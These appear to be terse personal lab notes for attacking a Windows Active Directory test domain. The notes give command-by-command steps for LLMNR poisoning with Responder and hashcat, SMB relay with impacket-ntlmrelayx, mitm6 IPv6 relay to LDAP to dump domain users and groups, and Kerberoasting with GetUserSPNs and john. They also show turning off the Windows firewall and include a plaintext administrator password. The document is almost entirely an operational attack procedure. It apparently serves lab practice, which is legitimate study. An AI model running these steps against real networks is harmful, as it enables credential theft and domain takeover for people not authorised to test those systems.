
## **Deploying domain,creating user&group,join vm** ##

Set ip

Host only

Off firewall

Join domain


## **LLMNRpoisoning** ##

sudo apt update

# **kali**

sudo apt install responder hashcat -y


# open terminal in kali

responder -I eth0 -dwv


##in win 10

win+R

\\network\file

-##**Kali**

mkdir lopa

cd lopa

nano hash.txt

nano password.txt

hashcat -m 5600 hash.txt password.txt






























## **SMB** ##



---**Kali Linux **

--Bash

echo "192.168.10.2" > target.txt

cat target.txt

sudo nano /etc/responder/Responder.conf


SMB = Off HTTP = Off HTTPS = Off



--Bash

sudo impacket-ntlmrelayx -tf target.txt -smb2support -i

--Bash

sudo responder -I eth0 -dw

##**server **

\\network\file

##**Kali**

nc 127.0.0.1 11000

---Plaintext

help

shares

---**if problem nc **

##**win10**

netsh advfirewall set allprofiles state off

net start lanmanserver

##kaLI

nmap -p 445 192.168.10.2







## **MITM6** ##


Sudo apt update


sudo apt install mitm6 -y


##**kali**


sudo mitm6 -i eth0 -d lopa.com



##**new terminal**

sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh lopa.com --no-acl --no-da -l /home/kali/Desktop/loot




sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh lopa.com --no-acl -l loot


##**client10**

#cmd

ipconfig /renew6


##**Windows 10-e Microsoft Edge**



http://server1.lopa.com


#check

cd ~/Desktop/loot 


ls -la


firefox domain_users.html domain_groups.html &


##**loot folder**

domain_users.html


##**kali Terminal 2-te --no-da diye command-ta chalan:**


sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh lopa.com --no-acl --no-da -l /home/kali/Desktop/loot


#Plaintext

http://portal.lopa.com



## **Kerberoasting Attack** ##


##PowerShell

New-ADUser -Name "SQL Service Acc" -SamAccountName "sqlservice" -UserPrincipalName 


setspn -a MSSQLSvc/sql.lopa.com:1433 sqlservice


##Kali

#date time fixed


sudo timedatectl set-ntp false

sudo date -s "2026-12-11 20:41:00"


cd /home/kali/Desktop

impacket-GetUserSPNs lopa.com/Administrator:'poi*8' -dc-ip 192.168.10.1 -request -outputfile kerberoast-hashes.txt

cat kerberoast-hashes.txt


nano password.txt


pass

Password123!

poi*8

xyz123


john --format=krb5tgs --wordlist=password.txt kerberoast-hashes.txt

john --show kerberoast-hashes.txt




